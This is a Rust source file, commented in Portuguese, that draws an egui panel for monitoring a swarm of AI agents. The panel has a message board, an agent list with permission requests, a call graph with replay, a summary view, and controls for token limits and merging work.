//! Painel do swarm (no lugar do painel do projeto): Quadro, Agentes, Grafo com replay, Resumo e
//! Dados. O que cada aba mostra é calculado em `crate::swarm::view`; aqui fica só o desenho e as
//! ações da pessoa (responder um pedido, trocar modelo, integrar, remover). Plano em `SWARM.md`.

use super::*;
use crate::swarm::board::{Entry as Line, Kind as LineKind};
use crate::swarm::engine::{Engine, Host, State};
use crate::swarm::mentions::COORDINATOR;
use crate::swarm::roster::{LandState, Role, Workspace};
use crate::swarm::view::{self, FrontState, Graph, View};
use crate::swarm::worktree::FileStat;
use std::rc::Rc;

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum SwarmTab {
    Board,
    Agents,
    Graph,
    Summary,
    Data,
}

/// As abas do painel; os dados brutos abrem pelo ⚙ (`SwarmTab::Data`).
const TABS: [SwarmTab; 4] = [SwarmTab::Board, SwarmTab::Agents, SwarmTab::Graph, SwarmTab::Summary];
/// Velocidades do replay.
const SPEEDS: [(f32, &str); 4] = [(0.5, "0,5×"), (1.0, "1×"), (2.0, "2×"), (4.0, "4×")];
/// Um post maior que isto aparece cortado no Quadro (inteiro na aba Dados).
const POST_SHOWN_MAX: usize = 4000;
/// Até que tamanho um pedido de permissão aparece inteiro na aba Agentes (e pode ser permitido dali).
const ASK_SHOWN_MAX: usize = 400;
/// Medidas das linhas do Quadro: recuo do texto (placa do autor), coluna do número, cabeçalho do
/// grupo, divisor "Novas" e o vão entre posts.
const GUTTER_L: f32 = 34.0;
const GUTTER_R: f32 = 50.0;
const NEWS_H: f32 = 26.0;
/// Linha de avisos do app recolhidos ("3 avisos do app").
const FOLD_H: f32 = 30.0;
const BODY: f32 = theme::FS_UI;

/// Medidas que mudam com a densidade (o ajuste de Aparência, o mesmo da conversa): cabeçalho do grupo, vão entre posts e altura da
/// linha do texto (em múltiplos do corpo).
#[derive(Clone, Copy)]
struct Density {
    head: f32,
    gap: f32,
    line: f32,
}

const COMFY: Density = Density { head: 30.0, gap: 6.0, line: 1.45 };
const COMPACT: Density = Density { head: 24.0, gap: 2.0, line: 1.3 };

fn density(compact: bool) -> Density {
    if compact { COMPACT } else { COMFY }
}
/// Onde fica guardado se a busca do Quadro está aberta (um `bool`) e o pedido de foco (um `()`).
fn board_search_id() -> Id {
    Id::unique("swarm-busca")
}

/// Lado da placa com as iniciais na linha de um agente.
const AGENT_PLATE: f32 = 30.0;
/// Caixa do ponto que pulsa na faixa "ao vivo" do Quadro.
const LIVE_DOT: f32 = 10.0;
/// Quantos pedidos a fila "Precisa de você" mostra; os outros aparecem na linha do agente.
const QUEUE_SHOWN: usize = 3;
/// Tempo por quadro para medir posts ainda não medidos (um quadro tem 16 ms).
const MEASURE_BUDGET: Duration = Duration::from_millis(5);
/// Quanto tempo o post para onde se pulou fica marcado.
const FLASH_S: f64 = 1.6;
/// Entrada de um post que chega com o Quadro na tela: esmaece e sobe isto em px.
const ENTER_RISE: f32 = 6.0;

struct Replay {
    /// Índice em `points` do post mostrado.
    i: usize,
    playing: bool,
    /// Quando (tempo do egui) passa ao próximo.
    due: f64,
}

#[derive(Clone, PartialEq)]
struct RowsKey {
    swarm: String,
    query: String,
    agent: Option<String>,
    /// Com `agent`: só as chamadas entre os dois (clique numa seta do grafo).
    pair: Option<String>,
    channel: Option<String>,
    width: u32,
    news: u64,
    compact: bool,
    /// Sequências de avisos do app abertas (pelo número do primeiro).
    open_notes: Vec<u64>,
}

struct Row {
    /// Índice em `Engine::entries`.
    idx: u32,
    top: f32,
    h: f32,
    head: bool,
    news: bool,
    /// Avisos do app seguidos recolhidos nesta linha (0: linha comum).
    fold: u32,
    /// Número do último post da linha (o próprio, ou o último aviso recolhido).
    end: u64,
}

/// As linhas do Quadro já medidas. Um post novo só mede o que chegou; mudar a busca, o filtro ou
/// a largura mede tudo de novo.
#[derive(Default)]
struct BoardRows {
    key: Option<RowsKey>,
    /// Quantas linhas do quadro já foram vistas.
    done: usize,
    /// Último post mostrado (índice em `entries`), para agrupar o seguinte.
    last: Option<usize>,
    news_done: bool,
    /// Número do primeiro aviso da sequência de avisos do app em curso.
    run: Option<u64>,
    rows: Vec<Row>,
    total: f32,
}

/// O que a pessoa pediu num quadro, aplicado depois do desenho.
enum Act {
    Open(u64),
    Stop(u64),
    Ask(u64, bool),
    Model(String, String),
    Land(String),
    LandAnswer(String, bool),
    Remove(String),
    Filter(String),
    Jump(u64),
    /// Teto de tokens e máximo de agentes.
    Limits(u64, usize),
    /// Arquivar as sessões do swarm (concluído).
    Archive,
    /// Só as chamadas entre dois agentes (seta do grafo).
    FilterPair(String, String),
}

pub(super) struct SwarmUi {
    /// De que swarm é o estado abaixo (busca, filtro, replay…).
    swarm: String,
    pub open: bool,
    pub tab: SwarmTab,
    query: String,
    agent: Option<String>,
    pair: Option<String>,
    channel: Option<String>,
    follow: bool,
    agents_query: String,
    show_removed: bool,
    /// Até que post a pessoa já viu, por swarm.
    pub(super) seen: HashMap<String, u64>,
    /// Primeiro post novo (divisor "Novas"), fixo enquanto o Quadro fica na tela.
    news: Option<(String, u64)>,
    /// Último quadro em que o Quadro foi desenhado.
    board_frame: Option<u64>,
    /// Posts depois deste número chegaram com o Quadro na tela, no instante dado: entram suaves.
    arrival: Option<(u64, f64)>,
    jump: Option<u64>,
    flash: Option<(u64, f64)>,
    rows: BoardRows,
    replay: Option<Replay>,
    hide_idle: bool,
    /// Sequências de avisos do app que a pessoa abriu (pelo número do primeiro aviso).
    notes_open: HashSet<u64>,
    /// Post do replay já levado ao Quadro (para pular até ele só quando muda).
    replay_shown: Option<u64>,
    draw_all: bool,
    uniform: bool,
    speed: f32,
    points: Option<(String, u64, Rc<[u64]>)>,
    graph: Option<(String, u64, u64, Rc<Graph>)>,
    /// Post cujas chamadas correm pelas setas do grafo (o mais novo, ou o do replay) e desde quando.
    edge_pulse: Option<(u64, f64)>,
    data_roster: bool,
    data_roster_lines: Option<((String, usize, usize, bool, u64), Rc<[String]>)>,
    summary: Option<(String, u64, Result<Option<View>, String>)>,
    /// Agente para onde a lista de agentes rola (ir ao próximo pedido pendente).
    scroll_to: Option<String>,
    /// Aba desenhada no último quadro (os testes conferem por aqui).
    pub drawn: Option<SwarmTab>,
    pub drawn_rows: usize,
    /// Número do primeiro post desenhado no Quadro.
    pub drawn_first: u64,
    /// Prévia do que entra ao integrar, por (sessão, commit pedido): roda `git` uma vez só.
    diffs: HashMap<(u64, String), DiffStat>,
    /// Sessões com a lista de arquivos da prévia aberta.
    diff_open: HashSet<u64>,
    /// Swarms que já avisaram que estão perto do teto.
    pub(super) warned: HashSet<String>,
    /// Rascunho dos limites (teto, máximo de agentes) enquanto o menu está aberto.
    limits: Option<[String; 2]>,
    /// Posts e novos por canal ("" = quadro aberto), por (swarm, último post, divisor "Novas").
    chan_counts: Option<(String, u64, u64, Rc<[ChannelCount]>)>,
    /// Quem tem trabalho por integrar, para o cartão de concluído, por (swarm, último post):
    /// roda `git` por agente, então não a cada quadro.
    done_left: Option<(String, u64, Rc<[String]>)>,
    /// A pessoa escondeu o cartão de concluído.
    done_hidden: bool,
}

/// Prévia do que entra: os arquivos (até `DIFFSTAT_MAX`) e quantos são, ou o erro do `git`.
type DiffStat = Result<(Vec<FileStat>, usize), String>;

/// Um chip de canal no Quadro.
#[derive(Debug, PartialEq)]
struct ChannelCount {
    name: String,
    posts: usize,
    new: usize,
}

/// Conta posts e novos (a partir de `news`) por canal, na ordem do registro; o quadro aberto
/// primeiro.
fn channel_counts(entries: &[Line], channels: &[String], news: u64) -> Vec<ChannelCount> {
    let mut out: Vec<ChannelCount> = std::iter::once(String::new()).chain(channels.iter().cloned()).map(|name| ChannelCount { name, posts: 0, new: 0 }).collect();
    for x in entries.iter().filter(|x| view::shown(x)) {
        let c = x.channel.as_deref().unwrap_or("");
        if let Some(k) = out.iter_mut().find(|k| k.name == c) {
            k.posts += 1;
            if news > 0 && x.n >= news {
                k.new += 1;
            }
        }
    }
    out
}

impl SwarmUi {
    /// O painel passou a mostrar outro swarm: busca, filtro, replay e saltos eram do anterior.
    fn enter(&mut self, swarm: &str) {
        if self.swarm == swarm {
            return;
        }
        *self = SwarmUi { swarm: swarm.to_string(), open: self.open, tab: self.tab, seen: std::mem::take(&mut self.seen), warned: std::mem::take(&mut self.warned), hide_idle: self.hide_idle, draw_all: self.draw_all, uniform: self.uniform, speed: self.speed, ..SwarmUi::default() };
    }
}

impl Default for SwarmUi {
    fn default() -> Self {
        SwarmUi {
            swarm: String::new(),
            open: false,
            tab: SwarmTab::Board,
            query: String::new(),
            agent: None,
            pair: None,
            channel: None,
            follow: true,
            agents_query: String::new(),
            show_removed: false,
            seen: HashMap::new(),
            news: None,
            board_frame: None,
            arrival: None,
            jump: None,
            flash: None,
            rows: BoardRows::default(),
            replay: None,
            hide_idle: false,
            notes_open: HashSet::new(),
            replay_shown: None,
            draw_all: true,
            uniform: true,
            speed: 1.0,
            points: None,
            graph: None,
            edge_pulse: None,
            data_roster: false,
            data_roster_lines: None,
            summary: None,
            scroll_to: None,
            drawn: None,
            drawn_rows: 0,
            drawn_first: 0,
            diffs: HashMap::new(),
            diff_open: HashSet::new(),
            warned: HashSet::new(),
            limits: None,
            chan_counts: None,
            done_left: None,
            done_hidden: false,
        }
    }
}

fn role_label(r: Role) -> &'static str {
    match r {
        Role::Coordinator => "coordenador",
        Role::Worker => "agente",
        Role::Verifier => "verificador",
        Role::Monitor => "monitor",
        Role::Narrator => "narrador",
    }
}

pub(super) fn state_label(s: State) -> &'static str {
    match s {
        State::NeedsYou => "Precisa de você",
        State::Stuck => "Parece travado",
        State::Paused => "Pausado (cota)",
        State::Working => "Trabalhando",
        State::Waiting => "Esperando",
        State::Removed => "Removido",
    }
}

/// Cor do estado: quem trabalha fica aceso (tinta), quem espera apagado; cor de verdade só para
/// o que pede ação (precisa de você, travado), e já dessaturada pela paleta.
fn state_color(s: State, p: &Palette) -> Color32 {
    match s {
        State::NeedsYou | State::Paused => p.warning,
        State::Stuck => p.danger,
        State::Working => p.ink,
        State::Waiting | State::Removed => p.text3,
    }
}

/// Bolinha de estado: cheia para quem age agora (trabalhando, pedindo, travado), vazada para quem
/// espera; `bg` separa a bolinha do que está atrás.
pub(super) fn paint_state_dot(painter: &egui::Painter, c: egui::Pos2, r: f32, s: State, p: &Palette, bg: Color32) {
    painter.circle_filled(c, r + 1.5, bg);
    let color = state_color(s, p);
    match s {
        State::Working | State::NeedsYou | State::Stuck => {
            painter.circle_filled(c, r, color);
        }
        State::Waiting | State::Paused => {
            painter.circle_stroke(c, r - 0.6, Stroke::new(1.3, color));
        }
        State::Removed => {
            painter.circle_stroke(c, r - 0.6, Stroke::new(1.3, color.gamma_multiply(0.6)));
            painter.line_segment([c - Vec2::splat(r * 0.5), c + Vec2::splat(r * 0.5)], Stroke::new(1.2, color.gamma_multiply(0.6)));
        }
    }
}

/// Placa do agente: a inicial numa placa neutra, um degrau acima do fundo, e, com `state`, a
/// bolinha no canto. Os agentes se distinguem pelo nome, não por cor.
fn paint_plate(painter: &egui::Painter, r: egui::Rect, name: &str, p: &Palette, state: Option<State>, bg: Color32) {
    let ink = if name == crate::swarm::roster::APP { p.text3 } else { p.text2 };
    painter.rect(r, CornerRadius::same((r.height() * 0.3) as u8), theme::raised_fill(p), Stroke::new(1.0, p.border), egui::StrokeKind::Inside);
    let initial = name.chars().next().map(|c| c.to_uppercase().to_string()).unwrap_or_default();
    painter.text(r.center(), egui::Align2::CENTER_CENTER, initial, theme::medium(r.height() * 0.5), ink);
    if let Some(s) = state {
        paint_state_dot(painter, r.right_bottom() - Vec2::splat(2.5), 3.6, s, p, bg);
    }
}

/// O texto de um post: `@nome` e `#12` realçados, `código`, **negrito** e itens de lista ("- ")
/// com marcador. Devolve também onde ficam os `#n` (em letras do texto desenhado), para o clique
/// levar ao post citado. `line`: altura da linha em múltiplos do corpo.
fn post_job(text: &str, p: &Palette, color: Color32, wrap: f32, line: f32) -> (egui::text::LayoutJob, Vec<(std::ops::Range<usize>, u64)>) {
    let text = if text.len() > POST_SHOWN_MAX {
        let mut end = POST_SHOWN_MAX;
        while !text.is_char_boundary(end) {
            end -= 1;
        }
        std::borrow::Cow::Owned(format!("{}…", &text[..end]))
    } else {
        std::borrow::Cow::Borrowed(text)
    };
    let mut job = egui::text::LayoutJob::default();
    job.wrap.max_width = wrap.max(40.0);
    let plain = egui::TextFormat { font_id: FontId::proportional(BODY), color, line_height: Some(BODY * line), ..Default::default() };
    let hot = egui::TextFormat { color: p.accent, ..plain.clone() };
    let bold = egui::TextFormat { font_id: theme::medium(BODY), ..plain.clone() };
    let code = egui::TextFormat { font_id: FontId::monospace(theme::MONO), background: p.hover, ..plain.clone() };
    // Acrescenta um trecho e devolve quantas letras o texto desenhado já tem.
    let mut chars = 0usize;
    let mut push = |job: &mut egui::text::LayoutJob, piece: &str, format: &egui::TextFormat| {
        if !piece.is_empty() {
            chars += piece.chars().count();
            job.append(piece, 0.0, format.clone());
        }
        chars
    };
    let b = text.as_bytes();
    let mut refs = Vec::new();
    let (mut i, mut from) = (0usize, 0usize);
    while i < b.len() {
        let c = b[i];
        // Marcadores são ASCII: cortar o texto neles nunca parte uma letra.
        let span = if (i == 0 || b[i - 1] == b'\n') && (c == b'-' || c == b'*') && b.get(i + 1) == Some(&b' ') {
            Some((i + 2, "• ", &plain))
        } else if c == b'`' {
            find_on_line(b, i + 1, b"`").filter(|close| *close > i + 1).map(|close| (close + 1, &text[i + 1..close], &code))
        } else if c == b'*' && b.get(i + 1) == Some(&b'*') {
            find_on_line(b, i + 2, b"**").filter(|close| *close > i + 2).map(|close| (close + 2, &text[i + 2..close], &bold))
        } else {
            None
        };
        if let Some((next, piece, format)) = span {
            push(&mut job, &text[from..i], &plain);
            push(&mut job, piece, format);
            (i, from) = (next, next);
            continue;
        }
        let boundary = i == 0 || !(b[i - 1].is_ascii_alphanumeric() || b[i - 1] == b'_');
        let end = if boundary && (c == b'@' || c == b'#') { mark_end(b, i) } else { i };
        if end > i {
            let at = push(&mut job, &text[from..i], &plain);
            if c == b'#'
                && let Ok(n) = text[i + 1..end].parse::<u64>()
            {
                refs.push((at..at + (end - i), n));
            }
            push(&mut job, &text[i..end], &hot);
            (i, from) = (end, end);
            continue;
        }
        i += 1;
    }
    push(&mut job, &text[from..], &plain);
    (job, refs)
}

/// Onde acaba o `@nome` (ou `@#canal`) ou o `#12` que começa em `i`; `i` se não é um.
fn mark_end(b: &[u8], i: usize) -> usize {
    let mut j = i + 1;
    if b[i] == b'@' {
        if b.get(j) == Some(&b'#') {
            j += 1;
        }
        let start = j;
        while j < b.len() && (b[j].is_ascii_lowercase() || b[j].is_ascii_digit() || b[j] == b'-') {
            j += 1;
        }
        if j == start || !b[start].is_ascii_lowercase() { i } else { j }
    } else {
        while j < b.len() && b[j].is_ascii_digit() {
            j += 1;
        }
        if j == i + 1 || j - i > 12 { i } else { j }
    }
}

/// Primeira ocorrência de `pat` a partir de `from`, sem passar do fim da linha.
fn find_on_line(b: &[u8], from: usize, pat: &[u8]) -> Option<usize> {
    let mut k = from;
    while k + pat.len() <= b.len() && b[k] != b'\n' {
        if &b[k..k + pat.len()] == pat {
            return Some(k);
        }
        k += 1;
    }
    None
}

/// Texto exibido de uma linha do Quadro: posts estruturados do narrador (`goal:/front:...`)
/// viram uma frase limpa em vez de despejar sintaxe crua no meio da conversa.
fn board_display_text<'a>(e: &'a Line, is_narrator: bool, searching: bool) -> std::borrow::Cow<'a, str> {
    if is_narrator && !searching && e.kind == LineKind::Post && let Some(v) = view::parse_view(&e.text, e.n) {
        let mut parts = Vec::new();
        if !v.phase.is_empty() {
            parts.push(v.phase);
        }
        if !v.fronts.is_empty() {
            parts.push(plural(v.fronts.len(), "frente", "frentes"));
        }
        let detail = if parts.is_empty() { String::new() } else { format!(" — {}", parts.join(", ")) };
        return std::borrow::Cow::Owned(format!("Resumo atualizado{detail}."));
    }
    std::borrow::Cow::Borrowed(&e.text)
}

impl BoardRows {
    /// Põe as linhas em dia com o quadro: tudo de novo se a busca, o filtro ou a largura
    /// mudaram (ou o quadro recomeçou); senão só o que chegou. Medir um quadro enorme de uma vez
    /// travaria a tela: o trabalho para ao passar de `MEASURE_BUDGET` e continua no quadro
    /// seguinte. Devolve se acabou.
    fn update(&mut self, painter: &egui::Painter, entries: &[Line], narrators: &HashSet<String>, key: RowsKey, p: &Palette) -> bool {
        if self.key.as_ref() != Some(&key) || entries.len() < self.done {
            *self = BoardRows { key: Some(key.clone()), ..BoardRows::default() };
        }
        let wrap = key.width as f32 - GUTTER_L - GUTTER_R;
        let d = density(key.compact);
        let searching = !key.query.is_empty();
        let started = Instant::now();
        for (i, e) in entries.iter().enumerate().skip(self.done) {
            // A conta inclui as linhas que o filtro esconde: procurar num quadro enorme também
            // é trabalho, e também para no teto.
            if (i - self.done) % 32 == 31 && started.elapsed() > MEASURE_BUDGET {
                self.done = i;
                return false;
            }
            // Canal "" é o quadro aberto (posts fora de canal).
            let pair_ok = match (&key.agent, &key.pair) {
                (Some(a), Some(b)) => view::between(e, a, b),
                _ => true,
            };
            if !pair_ok || !view::shown(e) || !view::matches(e, &key.query, key.agent.as_deref()) || key.channel.as_ref().is_some_and(|c| e.channel.as_deref().unwrap_or("") != c) {
                continue;
            }
            let news = key.news > 0 && e.n >= key.news && !self.news_done;
            self.news_done |= news;
            let note = e.kind == LineKind::Note;
            // Avisos do app seguidos viram uma linha só, até a pessoa abrir (na busca, não).
            let run = self.run.filter(|_| note && !news && !searching);
            if let Some(first) = run
                && !key.open_notes.contains(&first)
                && let Some(last) = self.rows.last_mut()
            {
                let before = last.h;
                last.fold = last.fold.max(1) + 1;
                last.end = e.n;
                last.h = if last.news { NEWS_H } else { 0.0 } + FOLD_H + d.gap;
                self.total += last.h - before;
                self.last = Some(i);
                continue;
            }
            self.run = if note { run.or(Some(e.n)) } else { None };
            let head = news || view::starts_group(self.last.map(|k| &entries[k]), e);
            let shown_text = board_display_text(e, narrators.contains(&e.from), searching);
            let body = painter.layout_job(post_job(&shown_text, p, p.ink, wrap, d.line).0).size().y;
            let h = if news { NEWS_H } else { 0.0 } + if head { d.head } else { 0.0 } + body + d.gap;
            self.rows.push(Row { idx: i as u32, top: self.total, h, head, news, fold: 0, end: e.n });
            self.total += h;
            self.last = Some(i);
        }
        self.done = entries.len();
        true
    }
}

/// Soma da prévia: "+12 −3 em 2 arquivos" (binários sem linhas).
fn diff_total(files: &[FileStat], total: usize) -> (u64, u64, String) {
    let add = files.iter().filter_map(|f| f.added).map(u64::from).sum::<u64>();
    let del = files.iter().filter_map(|f| f.removed).map(u64::from).sum::<u64>();
    let more = if total > files.len() { " (contando só os primeiros)" } else { "" };
    (add, del, format!("em {}{more}", plural(total, "arquivo", "arquivos")))
}

/// Os limites escritos no menu: o teto em milhões de tokens (vazio ou 0 = sem teto) e o máximo de
/// agentes. Devolve (tokens, agentes).
fn parse_limits(cap: &str, max: &str) -> Result<(u64, usize), String> {
    // Vírgula decimal (pontos, então, são de milhar); sem vírgula, o ponto é o decimal.
    let cap = cap.trim().replace(' ', "");
    let cap = if cap.contains(',') { cap.replace('.', "").replace(',', ".") } else { cap };
    let n: f64 = if cap.is_empty() { 0.0 } else { cap.parse().map_err(|_| "Escreva o teto como número, como 20 ou 2,5.".to_string())? };
    if !n.is_finite() || n < 0.0 {
        return Err("O teto não pode ser negativo.".into());
    }
    let max: usize = max.trim().parse().map_err(|_| "Escreva o máximo de agentes como número inteiro.".to_string())?;
    Ok(((n * 1_000_000.0).round().min(u64::MAX as f64) as u64, max))
}

/// O teto no rascunho, em milhões de tokens.
fn limits_draft(e: &Engine) -> [String; 2] {
    let cap = if e.meta.budget_tokens > 0 {
        let m = e.meta.budget_tokens as f64 / 1_000_000.0;
        if m.fract() == 0.0 { format!("{m:.0}") } else { agent::decimal_br(m, 1) }
    } else {
        String::new()
    };
    [cap, e.meta.max_members.to_string()]
}

/// Quanto leva o ponto que corre pela seta de uma chamada nova.
const EDGE_PULSE_S: f64 = 0.7;

/// Um ciclo do anel em volta de quem trabalha agora.
const PULSE_S: f64 = 1.8;

/// Anel que cresce e some em volta do ponto de quem trabalha agora: diz "ao vivo" sem piscar.
/// Nada com "Reduzir animações".
pub(super) fn paint_live_pulse(ui: &Ui, painter: &egui::Painter, c: egui::Pos2, r: f32, color: Color32) {
    paint_pulse(ui, painter, c, r, color);
}

fn paint_pulse(ui: &Ui, painter: &egui::Painter, c: egui::Pos2, r: f32, color: Color32) {
    if motion(ui.ctx(), 1.0) <= 0.0 {
        return;
    }
    let t = ((ui.input(|i| i.time) % PULSE_S) / PULSE_S) as f32;
    painter.circle_stroke(c, r * (1.0 + 1.6 * egui::emath::easing::cubic_out(t)), Stroke::new(1.2, color.gamma_multiply(0.55 * (1.0 - t))));
    ui.ctx().request_repaint_after(Duration::from_millis(33));
}

/// 0→1 (cubic-out) desde a primeira vez que `id` foi desenhado: a entrada de algo que acabou de
/// aparecer. 1 na hora com "Reduzir animações".
pub(super) fn appear(ui: &Ui, id: Id, dur: f32) -> f32 {
    let dur = motion(ui.ctx(), dur);
    if dur <= 0.0 {
        return 1.0;
    }
    let now = ui.input(|i| i.time);
    let born = ui.data_mut(|d| *d.get_temp_mut_or_insert_with(id, || now));
    let t = ((now - born) as f32 / dur).clamp(0.0, 1.0);
    if t < 1.0 {
        ui.ctx().request_repaint();
    }
    egui::emath::easing::cubic_out(t)
}

/// Linha de avisos do app recolhidos: "3 avisos do app", o começo do primeiro e a seta; o clique
/// abre a sequência.
fn paint_fold(ui: &mut Ui, painter: &egui::Painter, r: egui::Rect, n: u32, first: &str, id: Id, p: &Palette) -> egui::Response {
    let resp = ui.interact(r, id, Sense::click());
    let label = format!("{n} avisos do app");
    resp.widget_info(|| egui::WidgetInfo::labeled(egui::Role::Button, true, format!("{label}, recolhidos. Abrir")));
    let h = anim(ui, resp.id.with("hover"), resp.hovered());
    if h > 0.0 {
        painter.rect_filled(r, CornerRadius::same(theme::RADIUS_S), p.hover.gamma_multiply(h));
    }
    let mid = r.center().y;
    let plate = egui::Rect::from_center_size(egui::pos2(r.left() + 12.0, mid), Vec2::splat(18.0));
    painter.rect_filled(plate, CornerRadius::same(theme::RADIUS_S), p.hover);
    paint_icon(painter, plate.center(), "ⓘ", 12.0, p.text3);
    let g = painter.layout_no_wrap(label, theme::medium(theme::FS_SMALL), p.text2);
    let x = r.left() + GUTTER_L;
    let w = g.size().x;
    painter.galley(egui::pos2(x, mid - g.size().y / 2.0), g, p.text2);
    let preview = format!("· {}", first.lines().next().unwrap_or(""));
    paint_elided(painter, egui::pos2(x + w + 6.0, mid + 0.5), &preview, FontId::proportional(theme::FS_CAPTION), p.text3, r.right() - 24.0 - (x + w + 6.0));
    paint_chevron(painter, egui::pos2(r.right() - 10.0, mid), 0.0, p.text3);
    focus_ring(ui, &resp, r, theme::RADIUS_S, p);
    resp.on_hover_cursor(egui::CursorIcon::PointingHand)
}

/// Texto com algarismos tabulares (ver `tabular_job`) para um `Label`.
pub(super) fn tabular(ui: &Ui, text: &str, size: f32, color: Color32) -> egui::text::LayoutJob {
    tabular_job(ui.painter(), text, &FontId::proportional(size), color).0
}

/// Os números do conjunto em ordem (para comparar como chave).
fn sorted(set: &HashSet<u64>) -> Vec<u64> {
    let mut v: Vec<u64> = set.iter().copied().collect();
    v.sort_unstable();
    v
}

/// Distância de `q` ao segmento `a`–`b`.
fn dist_to_segment(q: egui::Pos2, a: egui::Pos2, b: egui::Pos2) -> f32 {
    let ab = b - a;
    let len2 = ab.length_sq();
    let t = if len2 > 0.0 { ((q - a).dot(ab) / len2).clamp(0.0, 1.0) } else { 0.0 };
    (q - (a + ab * t)).length()
}

/// O pedido aparece inteiro na aba Agentes (sem corte de `agent::clip`).
fn fits_whole(text: &str) -> bool {
    text.len() <= ASK_SHOWN_MAX
}

/// Campo de busca das abas: lupa, contorno e a largura dada.
fn search_box(ui: &mut Ui, p: &Palette, text: &mut String, hint: &str, width: f32) -> egui::Response {
    let out = egui::Frame::new().fill(p.raised).stroke(Stroke::new(1.0, p.border)).corner_radius(CornerRadius::same(theme::ROW_RADIUS)).show(ui, |ui| {
        ui.set_width(width.max(80.0));
        ui.add(
            TextEdit::singleline(text)
                .frame(egui::Frame::NONE.inner_margin(Margin { left: 30, right: 8, top: 6, bottom: 6 }))
                .desired_width(f32::INFINITY)
                .font(FontId::proportional(theme::FS_SMALL))
                .hint_text(RichText::new(hint).color(p.text3)),
        )
    });
    let r = out.response.rect;
    paint_icon(ui.painter(), egui::pos2(r.left() + 16.0, r.center().y), "⌕", 14.0, p.text3);
    if out.inner.has_focus() {
        ui.painter().rect_stroke(r, CornerRadius::same(theme::ROW_RADIUS), Stroke::new(1.0, p.border_strong), egui::StrokeKind::Inside);
    }
    out.inner
}

#[derive(Clone, Copy, PartialEq)]
enum Transport {
    Start,
    Prev,
    Play,
    Pause,
    Next,
}

/// Botão do replay, desenhado à mão (triângulos e barras) no tamanho dos botões de ícone.
fn transport(ui: &mut Ui, p: &Palette, kind: Transport, tip: &str, enabled: bool) -> egui::Response {
    let (r, resp) = ui.allocate_exact_size(Vec2::splat(theme::ICON_BUTTON), if enabled { Sense::click() } else { Sense::hover() });
    resp.widget_info(|| egui::WidgetInfo::labeled(egui::Role::Button, enabled, tip));
    let h = anim(ui, resp.id.with("hover"), enabled && resp.hovered());
    let bg = if enabled && resp.is_pointer_button_down_on() { p.border } else { p.hover.gamma_multiply(h) };
    if bg.a() > 0 {
        ui.painter().rect_filled(r, CornerRadius::same(theme::BUTTON_RADIUS), bg);
    }
    let color = if enabled { p.text2.lerp_to_gamma(p.ink, h) } else { p.text3.gamma_multiply(0.5) };
    let c = r.center();
    let painter = ui.painter();
    let tri = |cx: f32, right: bool| {
        let s = if right { 1.0 } else { -1.0 };
        egui::Shape::convex_polygon(vec![egui::pos2(cx - 3.5 * s, c.y - 5.0), egui::pos2(cx + 4.0 * s, c.y), egui::pos2(cx - 3.5 * s, c.y + 5.0)], color, Stroke::NONE)
    };
    let bar = |cx: f32| egui::Shape::rect_filled(egui::Rect::from_center_size(egui::pos2(cx, c.y), Vec2::new(2.0, 10.0)), CornerRadius::same(theme::RADIUS_XXS), color);
    match kind {
        Transport::Start => {
            painter.add(bar(c.x - 5.0));
            painter.add(tri(c.x + 1.5, false));
        }
        Transport::Prev => {
            painter.add(tri(c.x, false));
        }
        Transport::Play => {
            painter.add(tri(c.x + 0.5, true));
        }
        Transport::Pause => {
            painter.add(bar(c.x - 3.0));
            painter.add(bar(c.x + 3.0));
        }
        Transport::Next => {
            painter.add(tri(c.x, true));
        }
    }
    focus_ring(ui, &resp, r, theme::BUTTON_RADIUS, p);
    resp.on_hover_text(tip)
}

/// Rótulo de grupo com contagem e, quando recolhe, a seta.
fn group_label(ui: &mut Ui, p: &Palette, text: &str, n: usize, open: Option<bool>) -> bool {
    let (r, resp) = ui.allocate_exact_size(Vec2::new(ui.available_width(), 24.0), if open.is_some() { Sense::click() } else { Sense::hover() });
    let label = format!("{text} {n}");
    let g = tracked(ui.painter(), &label, FontId::proportional(theme::FS_CAPTION), p.text3, theme::TRACK_SMALL);
    let mut x = r.left() + 2.0;
    if let Some(open) = open {
        resp.widget_info(|| egui::WidgetInfo::selected(egui::Role::Button, true, open, &label));
        let o = anim(ui, resp.id.with("open"), open);
        paint_chevron(ui.painter(), egui::pos2(x + 4.0, r.center().y), o, p.text3);
        x += 14.0;
        focus_ring(ui, &resp, r, theme::RADIUS_S, p);
    }
    ui.painter().galley(egui::pos2(x, r.center().y - g.size().y / 2.0), g, p.text3);
    open.is_some() && resp.on_hover_cursor(egui::CursorIcon::PointingHand).clicked()
}

/// Fotografia ao vivo do turno em andamento de um agente de swarm.
pub(super) struct AgentLiveInfo {
    pub headline: Option<String>,
    pub preview: Option<String>,
    pub is_code: bool,
    pub elapsed: Option<String>,
    pub tokens: u64,
}

fn fmt_elapsed(secs: f64) -> String {
    let s = secs.max(0.0).floor() as u64;
    if s < 60 { format!("{s} s") } else { format!("{} min {:02} s", s / 60, s % 60) }
}

/// As sessões na ordem da sidebar, com os agentes de cada swarm logo abaixo do coordenador
/// deles (na ordem em que foram criados). `link`: (swarm, é o coordenador) de uma sessão de swarm.
/// Agente cujo coordenador não está na lista fica onde estava.
pub(super) fn agents_under_coordinator(ids: &[u64], link: impl Fn(u64) -> Option<(String, bool)>) -> Vec<u64> {
    let links: Vec<Option<(String, bool)>> = ids.iter().map(|id| link(*id)).collect();
    let coords: HashSet<&str> = links.iter().flatten().filter(|(_, c)| *c).map(|(s, _)| s.as_str()).collect();
    let mut out = Vec::with_capacity(ids.len());
    for (id, l) in ids.iter().zip(&links) {
        match l {
            Some((swarm, false)) if coords.contains(swarm.as_str()) => continue,
            Some((swarm, true)) => {
                out.push(*id);
                let mut team: Vec<u64> = ids.iter().zip(&links).filter(|(_, x)| matches!(x, Some((s, false)) if s == swarm)).map(|(i, _)| *i).collect();
                team.sort_unstable();
                out.extend(team);
            }
            _ => out.push(*id),
        }
    }
    out
}

impl App {
    /// O swarm (aberto no app) da sessão.
    pub(super) fn swarm_of(&self, sid: u64) -> Option<String> {
        self.store.session(sid).and_then(|s| s.swarm.as_ref()).map(|l| l.id.clone()).filter(|id| self.swarms.contains_key(id))
    }

    /// O painel do swarm ocupa o lugar do painel do projeto.
    pub(super) fn swarm_panel_shown(&self) -> bool {
        self.swarm_ui.open && self.store.selected_session.is_some_and(|s| self.swarm_of(s).is_some())
    }

    /// Estado do agente desta sessão, para a bolinha da sidebar (o coordenador não tem).
    pub(super) fn swarm_agent_state(&self, sid: u64) -> Option<State> {
        let l = self.store.session(sid)?.swarm.as_ref()?;
